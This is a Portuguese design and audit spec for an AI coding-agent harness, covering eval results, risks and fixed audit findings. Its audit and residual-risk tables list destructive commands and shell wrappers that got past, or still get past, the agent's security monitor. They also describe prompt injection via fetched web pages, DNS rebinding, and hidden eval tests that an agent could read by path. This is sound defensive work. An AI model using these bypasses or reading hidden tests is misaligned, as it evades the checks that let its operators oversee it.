| `src/tools/team.ts` | — | T4 | T4 | T4 | T1 |
| `src/tools/subagent.ts` | — | T4 | T4 | — | T1 |
| `src/hooks/registry.ts` | — | T4 | T3 | — | — |
| `src/operations/jail.ts` | T3 | — | T4 | — | T4 |
| `src/workers/runner.ts` | T5 | — | — | — | T4 |
| `src/subagents/profiles.ts` | — | — | T1 | — | T1 |

Onda 6: `src/workflows/spec.ts`/`wiki.ts` (W6-T1), `src/cli.ts` e `machine.ts` (W6-T2, só
`doctor` e a fiação do exportador) — `cli.ts` e `machine.ts` também são da W2-T3; o merge da
onda 6 vem antes, com conflito textual pequeno e localizado.

## 8. Medição

A suíte da Q11 é o instrumento das ondas 3–5. Regras:

1. **Tarefas:** as 5 salas da demo `os-study-planner` (01 Visão geral, 02, 03, 04,
   05 Simulados), cada uma com `task.md` no formato TAREFA.md, `repo@sha` fixo
   (anterior ao alinhamento já mesclado) e `check.sh` que falha nesse sha.
2. **Baseline:** `evals/baselines/baseline-<sha-do-hx>.json`, k=3, gerado ao fim da onda 2
   com o hx da onda 2. Toda comparação posterior roda as mesmas tarefas e modelos.
3. **Métricas por tarefa:** pass@1, pass^3, `usdEquivalent`, custo por tarefa
   resolvida, tokens não cacheados, `cacheHitRate`, iterações por fase, `wall_s`,
   `failureClass`, taxa de `edit_file` ERRO e `run_command` BLOQUEADO.
4. **Exclusões:** tentativas `provider`/`config` saem do denominador e são reportadas
   à parte; se > 1/3 das tentativas, a comparação é inválida.
5. **Decisão:** diferença dentro do intervalo bootstrap = "dentro do ruído" (não
   prova ganho nem perda). Regressão = pass@1 cai > 1 tarefa ou USD sobe > 25%.

| Onda | Hipótese medida | Métrica decisiva |
|---|---|---|
| 1 (pré-baseline) | Desfechos honestos | Nº de tentativas com `outcome = completed` e oráculo falhando → deve ser 0 |
| 3 | Q16/Q18/Q20 não pioram; Q22/Q23 reduzem custo | pass@1 sem regressão; iterações do CORRECT e do reviewer; USD/tarefa resolvida |
| 3 | Q12 + Q18 não quebram cache | `cacheHitRate` não cai |
| 4 | Q26 cascata, Q28 escalonamento, Q29, Q33 só entram com dado | Q11.6 (ERRO ≥ 5%, BLOQUEADO frequente), tokens/tarefa, `wall_s` |
| 5 | Q35/Q36 | só com compactação disparando ou gatilho §11 |

### 8.1 Medição pós-auditoria

Rodada de 2026-10-03 sobre o `main` @ `df34c2d`, backend `jail` padrão (o overlay da suíte
não declara backend), CLIProxy real, `claude-sonnet-5`, k=3, casos 01–08. Baseline versionado
em `evals/baselines/baseline-df34c2d.json`; o anterior (`baseline-f05ae73.json`, casos 01–05) fica
como está para comparação. Custo em USD equivalente de API.

| Métrica | `df34c2d` (01–08) |
|---|---|
| Tentativas válidas | 24 de 24 (0 excluídas por provider/config) |
| pass@1 / pass^k | 87,5% (7 de 8 tarefas) / 7 de 8 |
| Tentativas aprovadas pelo oráculo | 21 de 24; limpas 19 de 21 (03 #1 e 05 #1 passaram com `completed_unreviewed`/agent) |
| Custo | USD 11,47 no total; USD 0,55 por tarefa resolvida |
| Tokens | 9,74 M (0,91 M não cacheados); `cacheHitRate` 90,2% |
| Médias por tentativa | 22,5 iterações; 231 s |
| Ferramentas | `edit_file` ERRO 1 de 124 (0,8%); `run_command` BLOQUEADO 42 de 173 (24,3%) |
| Por caso | 01–07: 3 de 3 cada; **08: 0 de 3** |

**Comparação com `baseline-f05ae73`** (`hx eval --compare`, só os 5 casos em comum): tarefas
resolvidas 5 → 5; tokens por tentativa −4,2% (IC95 [−22,9%, +17,2%], dentro do ruído);
`wall_s` 174 → 226 s. O aumento de tempo não é atribuível: a rodada dividiu a máquina com
seis trilhas de correção em paralelo e é a primeira com o jail. Veredito do comparador:
dentro do ruído, sem regressão.

**Achados da rodada**

- **M2 violado no caso 08.** As três tentativas terminaram `completed`, com portões verdes e
  revisor aprovando, e o oráculo reprovou. É o desfecho que a onda 1 queria eliminar
  ("completed" com o contrato não cumprido): o revisor não pegou o que os testes ocultos
  pegam. O JSONL não dizia qual critério falhou; desde `26e5645` a tentativa grava
  `oracleFailures` e o `hx eval` imprime as linhas `FALHA`. Próximo passo: rodar o caso 08
  de novo para ver o critério e decidir entre endurecer o revisor ou a tarefa.
- **`run_command` BLOQUEADO 24,3%** (42 de 173) passa do limiar de "BLOQUEADO frequente" da
  Q11.6: é o dado que a Q26 (cascata) e a Q28 pediam. Exemplos vistos nas runs reais: o
  revisor tentando `cd /tmp 2>/dev/null; true` e `git log` fora da allowlist.
- **Jail sem dependências na sala.** A primeira tentativa da rodada (em `7896c4d`) mostrou o
  agente sem `node_modules` dentro do jail: a sala recebia um symlink para fora da raiz, que
  o jail não monta (`jail.ts` `mountPath`). Corrigido em `df34c2d` (cópia reflink em disco,
  `HX_EVAL_DIR`); os testes da suíte voltaram ao symlink em `26e5645`.

**Validação real** (clones do `os-study-planner`, backend `jail`, proxy real):

| Cenário | Resultado |
|---|---|
| `hx run` completo, tarefa A (`calculateRisk` recusa entrada inválida) | `completed`, revisor aprovou, USD 0,12 |
| `hx run` completo, tarefa B (`riskLabel`) | `completed`, revisor aprovou, USD 0,14 |
| `hx run --revert <id> --dry-run` | lista os 3 arquivos do run e não toca a árvore |
| Run morto (SIGTERM) depois do IMPLEMENT → `hx resume` | retoma no VALIDATE e conclui `completed` |
| Run morto na **primeira** fase → `hx resume` | antes de R8: recusado ("run sem state.json"); `hx run` headless sem tratamento de sinal, sem report e sem selo. Depois de R8 (`8627d94`): SIGINT → saída 130, `halted_user`, report e selo; `hx resume` conclui `completed` (USD 0,11) |

| # | Critério | Como se verifica | Estado |
|---|---|---|---|
| M1 | Baseline 01–08 com k=3 gravado em `evals/baselines/` e comparado ao `baseline-f05ae73` pelas regras desta §8 | `hx eval` (resumo e comparador) | feito: `baseline-df34c2d.json`, comparação acima |
| M2 | Nenhuma tentativa com `outcome = completed` e oráculo falhando | resumo do `hx eval` | **falhou**: 3 tentativas do caso 08 (achado acima) |
| M3 | Um `hx run` real no backend `jail` padrão conclui com portões verdes, e um workflow `spec` real num worktree mantém `escopo-docs` verde (Q44.2) | `report.json` das runs reais | **feito**: `hx run` real (tabela acima) e workflow `spec` real num worktree (`20261007T105559-261b5e`: DRAFT → VALIDATE → CORRECT → VALIDATE → REVIEW aprovado; `escopo-docs`, `spec-completa` e `wiki-regressao` verdes; produziu a SPEC-0017) (A85) |

### 8.2 Primeiro baseline da suíte `observatorio` (Q59)

Rodada de 2026-10-06 sobre `feat/eval-observatorio` @ `50b2f1b`, backend `jail`, CLIProxy real,
`main = claude-sonnet-5-5`, revisor `gpt-5.6-terra` com cadeia para `claude-sonnet-5`, k=1, um
caso por invocação (`--only`, teto de 520 s por tentativa) e os três JSONL juntados em
`evals/baselines/baseline-observatorio-50b2f1b.json`.

| Caso | Oráculo | Desfecho | Revisor | USD | Tokens | wall_s |
|---|---|---|---|---|---|---|
| 01-runs-reais (F1b) | passou | `completed` | APPROVED | 0,385 | 385 312 | 204 |
| 02-api-de-runs (F2) | passou | `completed` | APPROVED | 0,319 | 254 457 | 163 |
| 03-payload-api (F3d-3) | passou | `completed_unreviewed` | sem veredito (12 iterações esgotadas) | 0,621 | 643 780 | 379 |

pass@1 100% (3/3), US$ 1,32 no total, **US$ 0,44 por tarefa resolvida**, cache 83%, 15 iterações
em média, **0 aprovações falsas (M2)**. Achados: o `gpt-5.6-terra` respondeu 429
(`usage_limit_reached`/`model_cooldown`) em toda chamada das três revisões e o fallback
`claude-sonnet-5` revisou; no caso 03 o revisor gastou as 12 iterações (`max_iterations` do perfil)
lendo e o run saiu `completed_unreviewed` (classe `agent`). Antes desta rodada, nenhuma tentativa
chegava ao modelo (A70).

## 9. Riscos

| Risco | Mitigação |
|---|---|
| CLIProxy sem auth impede o critério de saída real da onda 1 e a Q11 | e2e com LLM falso fecha a onda 1; a onda 2 exige proxy (registrado como operação do operador em [Visão geral e por onde começar](../concepts/visao-geral-e-por-onde-comecar.md)) |
| Q01/Q03 cortam runs que antes "passavam" | É o objetivo; Q11 mede |
| Q04 quebra comandos usados pelos perfis | Tabela de casos com os comandos dos runs reais; mensagem diz a parte bloqueada |
| Preço de catálogo desatualizado | Data na tabela + override por config + `usdKnown` |
| Conflitos de merge entre trilhas | Matriz §7.1; dependências "→ depois de" explícitas |
| Custo da suíte | 5 tarefas, k=3, sem paralelismo; custo reportado por rodada |

## 10. Critérios de aceite da spec

| ID | Critério | Como se verifica |
|---|---|---|
| S1 | H01–H30 e as 18 melhorias da revisão cética mapeadas | §5.1 e §5.2 |
| S2 | Cada item incluído tem evidência arquivo:linha e critérios com "Como se verifica" | §6 |
| S3 | Trilhas de uma mesma onda com arquivos disjuntos | §7 e §7.1 |
| S4 | `bun run check` verde (só docs mudam) | comando |
| S5 | Q40–Q47 com evidência conferida; o que não se confirmou está em §4.1 (A12–A18) | §6 Onda 6 e §4.1 |
| S6 | Todo achado da auditoria das ondas 1–5 tem destino: corrigido numa trilha R1–R7 com teste que falha sem a correção, ou registrado como risco residual | §12 |
| S7 | Medição pós-auditoria preenchida com o baseline 01–08 e a validação real | §8.1 (preenchida; M2 falhou no caso 08, M3 parcial) |

## 11. Lacunas de evidência e gatilhos

| # | Lacuna | Gatilho / experimento que fecha |
|---|---|---|
| L1 | Placares TB 2.1 e "Codex usa 3–4× menos tokens" só em agregadores | Não fechar no hx: nenhum item depende deles. Reabrir só se um dossiê confirmar na fonte primária |
| L2 | Estudo B1 do Copilot sem números por par | Idem L1 |
| L3 | Cursor, Claude Code, Devin, Antigravity: núcleo fechado ou só doc | Nenhum item depende só deles; reabrir se um padrão for copiado com base só neles |
| L4 | Ganhos da hashline (6,7%→68,3%) e +6,7 pp do code mode | **Fechada (Q62):** ERRO de edição 1,47% (< 5%); o experimento A×B não se paga |
| L5 | Variância de benchmarks de harness | Q11 com k=3 publica a própria variância |
| L6 | CLIProxy repassa `cached_tokens`? | **Fechada positivamente** em 2026-10-03 (A13): `prompt_tokens_details.cached_tokens` = 7313 na 2ª chamada idêntica. Q12.3 ainda confirma no `events.jsonl` |
| L7 | 50 de 54 diretórios de run sem `events.jsonl` | Q14.3 no os-study-planner; Q09.6 elimina a causa provável (`events.ts:21`) |
| L8 | Taxa real de falha de `edit_file` e de BLOQUEADO (amostras 8 e 15) | **Fechada (Q62):** `edit_file` 2,0% nos runs reais (9/445, todos `'old' não encontrado`) e 0,4% nos evals (1/236); BLOQUEADO 5,5% real (27/493), 24,3% na smoke `df34c2d`, 3,7% na suíte observatorio |
| L9 | Efeito de exceção num gate no `report.json` | Parcialmente fechada (A10); fecha com Q08.4 + Q19.1 |
| L10 | Semântica de custo via assinatura | **Fechada** pelo operador (D1) |
| L11 | "?" na matriz do Júri são ausência de evidência | Sem experimento no hx; não bloqueia item |
| L12 | Adoção dos harnesses não medida | Fora de escopo |
| L13 | O limite de exploração (aviso 12 / corte 20) nunca disparou num run real | **Fechada (Q62):** corte 3× (`20261005T121853-dc9700`, `20261005T130658-6602e3`, `20261006T003651-79e48c`, todas tarefas da TUI em Go) e aviso 41× |
| L14 | Compactação nunca exercitada em produção (máx. 112k tokens/chamada, Q62) | Q35 só quando `compaction` aparecer em ≥ 1 run da Q11 ou do `hx stats` (microcompactação a 150k, compactação a 200k) **2026-10-07:** Q35 já estava no `main` (`abe586a`); só os testes de guarda entraram (A81) |
| G1 | Gatilho de Q36 (PLAN) | Q11 mostra ≥ 2 de 5 tarefas falhando por plano errado (critérios lidos e não cobertos) com custo medido. **Q62:** 0 de 2; a suíte observatorio grava `oracleFailures` e alimenta a contagem **2026-10-07:** Q36 implementado por decisão do operador (A82); o gatilho segue medindo se o PLAN paga |
| L15 | Escopo de projeto do ai-memory (A15): `basename` no hx × `shared_slot` no servidor | Q43.5; `project` explícito em `[memory]` de cada projeto |
| L16 | O servidor ai-memory local não expõe `POST /observe` (404) nem escuta na porta padrão 7077 (A14) | **Fechada** em `7fb49bf` e `43ac01d`: busca/handoff via MCP Streamable HTTP em `{url}/mcp`, porta padrão 49374, exportação pelo `POST /hook` real |
| G3 | Gatilho de Q41 | Q12.1 mergeado + `cacheHitRate` de ≥ 3 runs reais com wiki ativa. **Q62:** Q12.1 mergeado; 0 runs com wiki ativa **2026-10-07:** Q41 implementado por decisão do operador (A83); Q41.2 vira medição a posteriori |
| G4 | Gatilho de Q44 | **Disparado e cumprido:** Q31 decidido (D7) e git num worktree resolvido (A12b); o lockdown foi abandonado para workers (A18) |
| G5 | Gatilho de Q46 | ≥ 5 casos reais de informação que só existia no ai-memory. **Q62:** 0 em 28 runs; Q46 fechado até o primeiro caso **2026-10-07:** Q46 implementado por decisão do operador (A84) |
| G2 | Gatilho de MCP cliente / LSP | Primeira tarefa real que exija ferramenta de terceiro / erro de navegação que `grep`+`tsc` não resolvam **2026-10-07:** LSP construído por decisão do operador (SPEC-0017, ADR-0029, A85) |

## 12. Resultados da auditoria das ondas 1–5

Auditoria cética de 2026-10-03 sobre `main` @ `64eb5b5` (`pesquisas/reports/Auditoria SPEC-0013
ondas 1-5.md`, fora deste repositório). Verde não provava correção: os achados abaixo passavam
em todos os testes. Cada trilha de correção provou o vermelho (teste falha sem a correção)
antes do verde e foi mesclada no `main` com `--no-ff`.

### 12.1 Achados e onde foram corrigidos

| Trilha | Sev. | Item | Achado | Correção (commit · merge) |
|---|---|---|---|---|
| R1 | ALTA | Q25 | `hx run --revert` restaurava todo caminho diferente do snapshot: revertia edição do usuário e apagava arquivo novo não commitado | `sealSnapshot` grava o estado final no fim do run; o revert só toca caminhos que o run mudou e que continuam como o run deixou; o resto vira conflito; sem selo, recusa; `--dry-run` (`9792fee` · `691b93e`) |
| R2 | ALTA | Q30 | Isolamento por worktree do `spawn_team` não ligado em produção; `isolation:"worktree"` sem suporte rodava no root sem erro; filho que commitava perdia o trabalho; filho partia do HEAD | Ligado no `Orchestrator` (backend local), recusa explícita sem suporte, patch contra o commit base, worktree a partir do working tree do pai, ferramentas do filho num `Sandbox` enraizado no worktree (`87289c4` · `59aaf08`) |
| R3 | ALTA | Q24 | `hx resume` quebrava em CORRECT (`report?.feedback is not a function`); `halted_user`/`time_limit`/`halted_no_progress` recusados como "já concluído" | `loadResumeState` reconstrói o relatório; esses desfechos (e `halted_llm_error`, `failed_exception`, `halted_budget`) voltam à última fase; testes e2e com `Orchestrator` real e CLI (`83f0384` · `6ae3b9e`) |
| R4 | MÉDIA | Q21, Q22, Q23 | `condenseOutput` podia devolver mais que a entrada (`slice(-0)`); diff do handoff/revisor ignorava arquivo novo e repo sem commit; falha do git virava diff vazio silencioso | Teto rígido (falhas ≤ metade do orçamento); `git add -N` num índice temporário; árvore vazia sem HEAD; aviso "diff indisponível" e `review_diff_unavailable`; `.ai/runs/**` e `.hx/runs/**` fora do diff (`f7d66ca` · `677f93d`) |
| R5 | MÉDIA | Q32 | `security_monitor` bloqueava `bun test 2>&1 \| tail -50` e deixava passar `rm --recursive --force`, `rm -R`, `find -delete`; `protected_paths` casava o texto cru (`./docs/../config.toml`, absoluto, `.git/hooks/`, `sub/.env`) | Mesmo parser do `shell.ts`; destrutivos reconhecidos atrás de `sudo`/`env`/`xargs`; caminhos resolvidos a partir da raiz, seguindo symlink, fora da raiz negado (`f8025a2` · `35d99ef`) |
| R6 | BAIXA | Q35, Q37 | `history-<n>.jsonl` gravava o transcript completo sem `HX_LOG_PAYLOADS` (tensão com D4); acima de 32 KiB o corte removia o AGENTS.md mais específico | Só metadados por padrão (conteúdo redigido só com `HX_LOG_PAYLOADS=1`); `fitSpecificFirst` preserva o mais específico e corta os gerais (`b1185bc` · `7a9bdb5`) |
| R7 | resíduos | Q24, Q25, Q30, Q32, Q37 | `runId` do resume não validado (`../../fora`); `bash -c "rm -rf x"` e `sudo -u root rm -rf` passavam; `run_command` do filho escrevia no `node_modules` do pai; AGENTS.md symlink para fora entrava no prompt; `--revert` sem validação de `runId` | `assertRunId` no resume e no revert; wrappers e `sh -c` examinados recursivamente; `node_modules` do filho é cópia (`cp -a --reflink=auto`) e os worktrees vão para `<git-common-dir>/hx-worktrees`; symlink fora da raiz vira `instructions_skipped`; teste documental do glob `docs/adr/**` (`f77ab06`, `eae7b2b` · `7896c4d`) |


Depois da R7, a validação real (§8.1) e os riscos residuais da §12.2 viraram mais trilhas, com
a mesma regra (vermelho provado antes do verde):

| Trilha | Origem | Achado | Correção (commit · merge) |
|---|---|---|---|
| eval | validação real | No jail, a sala do eval recebia `node_modules` por symlink para fora da raiz, que o jail não monta: o agente ficava sem dependências | Sala em disco (`HX_EVAL_DIR`, padrão `~/.cache/hx/eval`) e `node_modules` copiado com reflink (`a54f582` · `df34c2d`) |
| R8 | validação real | Run morto na primeira fase não tinha `state.json` (não retomável); `hx run` headless sem tratamento de SIGINT/SIGTERM (sem report, sem selo) | `state.json` gravado no início do workflow; `Orchestrator.interrupt` → `halted_user`, report, selo, saída 130/143; 2º sinal força (`c94a8d9` · `8627d94`) |
| S1 | R8 | 1º sinal esperava a chamada ao LLM em curso; runners `claude_agent`/`claude_api` sem abort; `--agentic` saía `interrupted` | `AbortSignal` até o `fetch` do LLM; abort mata o grupo do processo dos runners; `--agentic` sai `halted_user`; handlers de sinal removidos ao fim (`3b9fcf8` · `a630f23`) |
| S2 | R5/R7 | `su -c` e opção de wrapper desconhecida enganavam o `security_monitor`; o `workers.toml` em `.ai/` desprotegido; `tsc` não tipava `.ai/hooks/` | `su -c` examinado; opção desconhecida torna o hook conservador; `timeout`/`nice`/`nohup`/`stdbuf`/`ionice`; `.ai/*.toml` protegidos; `.ai/hooks` no `tsconfig` (`cbbee5f` · `4897bec`) |
| S3 | R1/R2/R7 | Snapshot gravava segredos não ignorados; filho sem `node_modules` no macOS | Segredos (`isSecretPath`) fora do git sombra e intocados pelo revert; cópia por plataforma (`cp -cR` no macOS, `cpSync` de reserva) com aviso de cópia lenta (`9d0d7e4` · `1868462`) |
| S4 | R3 | Resume não conferia raiz/HEAD; `phases` duplicava a fase interrompida | Raiz e HEAD no `state.json`; outra raiz recusada; HEAD avançado recusado salvo `--force` (`resume_head_mismatch`); commit do próprio run não conta; sem duplicata (`2593e29` · `e7d8efe`) |
| S5 | R4/R6 | `feedback()` sem o comando do portão; bloco de AGENTS.md passava 32 KiB com a nota; compactação resumia `skill_open`; escrita por `run_command` fora dos arquivos tocados | Comando no feedback; bloco ≤ 32 KiB; skill aberta re-injetada; `run_command` registra o que mudou no `git status` (`fbef312` · `2c3662a`) |
| S6 | R4 | Caça ao teste intermitente: `--rerun-each` quebrava o preload de `TMPDIR` (ENOENT a partir da 2ª passada) | Preload mantém o base com `--rerun-each` (`58da592` · `c5bd8bf`) |
| eval | §8.1 | O JSONL do eval guardava só o exit do oráculo (caso 08 reprovado 3/3 sem saber por quê); os testes da suíte copiavam `node_modules` a cada sala (picos de CPU) | `oracleFailures` na tentativa e impresso pelo `hx eval`; testes da suíte ligam o `node_modules` (`718b8eb` · `26e5645`) |

Q02, Q35.1–3, Q37.1 e Q43 saíram **OK** na auditoria (ressalvas baixas); Q36 não é verificável
por desenho (G1).

### 12.2 Riscos residuais (registrados pelas trilhas, sem correção)

Atualizada depois de R8 e S1–S6; o que essas trilhas fecharam saiu da tabela.

| Origem | Risco |
|---|---|
| R1 | Edição do usuário **durante** o run entra no estado final e é revertida com o run; runs anteriores ao selo não são reversíveis; revert sem `--dry-run` aplica direto |
| R2/R7/S3 | Isolamento por worktree só no backend local (ssh/container/jail recusam com erro); worktree órfão após SIGKILL até `git worktree prune`; em ext4 a cópia do `node_modules` é cópia real em disco; o caminho do macOS só foi testado pelo argv |
| R3 | A fase retomada recomeça do zero (conversa perdida, custo pago de novo, sem dedupe de efeitos); Q24.4/Q24.5 sem teste forte |
| R4 | `--path-format=absolute` exige git ≥ 2.31 |
| S2 | Wrappers fora da lista (`setsid`, `taskset`, `unshare`, `ssh host cmd`, `python -c`, `busybox sh`) ainda passam; opção desconhecida gera falso positivo (`sudo --nova grep -r kill src` bloqueado); comparação de caminho diferencia maiúsculas; ADR criado por `hx wiki new adr` não é editável por `edit_file` |
| S3 | Filtro de segredos também deixa `credentials`, `*.p12`, `.gnupg/` fora do snapshot, e o revert não os desfaz; o aviso de cópia lenta dispara com a máquina carregada mesmo com reflink |
| S5 | `run_command` não detecta reedição de arquivo que já estava sujo (o porcelain não muda) |
| Testes | Uma falha intermitente sob carga, não reproduzida isolada: o `vite build` do caso 07 morto por SIGKILL em `test/eval/cases.test.ts` (três oráculos `it.concurrent`); sem OOM no log do kernel |
| Jail | Rede de domínio cobre só clientes SOCKS (ex.: `curl` via `ALL_PROXY`) por socket unix: o ai-jail nega TCP em loopback, então `bun install`/`npm`/`pip`/`git` por rede dentro do jail não são suportados; túnel TLS opaco (sem inspeção de SNI) |
| Q50 | **DNS rebinding:** o `web_fetch` confere os endereços e depois o `fetch` resolve o nome de novo; um DNS hostil pode trocar o IP público por um interno entre as duas resoluções (o redirecionamento manual reconfere cada salto, não a conexão). Fechar exige conectar no IP conferido com SNI/`Host` do nome |
| Q50 | **Injeção de conteúdo:** o texto buscado entra no contexto do researcher; a defesa é de prompt (`<untrusted_web_content>`, perfil e skill) e de escopo (o researcher só lê, sem `run_command` nem escrita), não de código. Uma instrução injetada ainda pode enviesar o relatório que o pai recebe |
| Q50 | **Vazamento por consulta:** a internet é aberta; o que vai na URL ou na consulta sai da máquina. Mitigado por prompt (sem código/segredo em consulta), pela redação no evento e pelo `hx doctor`, que mostra quem tem rede; não há filtro de conteúdo de saída |
| Q50 | DuckDuckGo pode limitar a taxa ou mudar o HTML: o `web_search` devolve `ERROR` (sem resultado), sem alternativa automática |
| Q51 | **Run legítimo e mudo:** um único passo sem evento por mais de `max_idle_seconds` — `claude -p` (o runner só emite início e fim), worker longo ou portão (`runGates` não emite por portão até terminar) — é parado como ocioso. Mitigação: o limite é de 1 h e configurável (0 desliga) |
| Q51 | Portão e preflight não recebem o sinal de abort: o watchdog dispara, mas o run só fecha quando o passo em curso devolve |
| Q52 | **Run agêntico sem commit:** um gerente que termina sem nenhuma tentativa de `commit` mantém o desfecho dele (`completed` se terminou bem); o desfecho só lê o que aconteceu, não o que faltou tentar |
| Q52 | **Cobertura por nome de agente:** uma delegação que falhou é dada como coberta por qualquer delegação posterior bem-sucedida ao mesmo agente, mesmo de outra parte da tarefa; o `report.json` não sabe se o escopo era o mesmo |
| Q52 | A sessão interativa (`openSession`) continua com os filhos no `[budget]` normal; só o `hx run --agentic` troca para `[budget_agentic]` |
| Q53 | O filtro não modela `$'…'` nem expansão de chaves `{a,b}`: o texto passa como argumento e o bash o expande; a allowlist continua checando o programa de cada parte, então isso não abre um programa novo, mas o argv real pode diferir do que o filtro viu |
| Q56 | O run destacado não tem dono: se ninguém chamar `hx_status`, um run travado só para no limite de inatividade (Q51) ou no total (3 h); o `hx_runs` mostra `stopped` quando o processo morreu sem `run_end` |
| Q56 | `hx_interrupt` só alcança runs desta máquina (pid local); run lançado em outra máquina não é interrompido pelo MCP |
| Q57 | **Salvamento com sujeira alheia:** o diff de antes do IMPLEMENT é a base; um processo de fora que mude o working tree durante a fase conta como trabalho do agente e leva aos portões (que decidem) |
| Q57 | A lista de arquivos novos são os não rastreados no fim da fase: arquivo não rastreado que já existia antes do run aparece como novo para o revisor e pode gerar `stray_file_suspect` |
| Q57 | `stray_file_suspect` é por nome: rascunho com nome comum (um a2.test.ts) passa sem aviso; o filtro real é o revisor |
| Q58 | A detecção é pelo texto do erro do provedor; se ele mudar a mensagem, o 400 volta a ser fatal (e o teste não percebe). O modelo marcado como sem streaming fica assim até o processo acabar |
| Q59 | Suíte pequena e no teto: 3 casos, k=1, 3/3 no primeiro baseline; pode não separar uma regressão de ruído. Mais casos ou k=3 antes de usar o comparador como portão |
| Q59 | O revisor real foi o fallback: com o `gpt-5.6-terra` em 429, a medida de M2 vale para o `claude-sonnet-5`. A cada chamada o hx repede o modelo primário (o cooldown de 15 min da A46 cobria 400 de catálogo, não 429; resolvido pela Q60) |
| Q59 | `max_iterations = 12` do revisor não basta para a mudança da F3d-3 (`completed_unreviewed`); aprovação falsa não ocorreu, mas revisão inconclusiva também não prova nada |
| Q59 | `reference/` e os testes ocultos ficam em `evals/`, fora da sala; com `backend = "local"` (sem jail) o agente poderia lê-los por caminho absoluto |
| Q59 | Os demais `Bun.spawn` do `src/` sem `env` explícito também não veem mutação do `process.env`; só o do `hxAgent` dependia disso (A70) |
| Q60 | Detecção pelo texto do erro: se o provedor mudar a mensagem, a cota esgotada volta a ser repedida a cada chamada (sem quebrar nada, só mais lento). Uma conta re-autenticada no proxy só volta a ser usada quando os 15 min expiram |
| Q61 | O turno final do revisor decide sem poder abrir arquivo: pode reprovar por não ter visto (o prompt manda reprovar só o que contradiz). Os oráculos das F4/F5c/F6 aceitam leituras que a tarefa deixa abertas (formato de `dia`, ordem, nível de cada alerta); uma solução que acerte essas escolhas de outro jeito passa |
| Q62 | A medição da Q29 é aproximada: os eventos guardam 300 caracteres do resultado e o tamanho sai do crescimento do prompt (piso 3,1%, teto 72% se cada turno de várias ferramentas contar inteiro) |
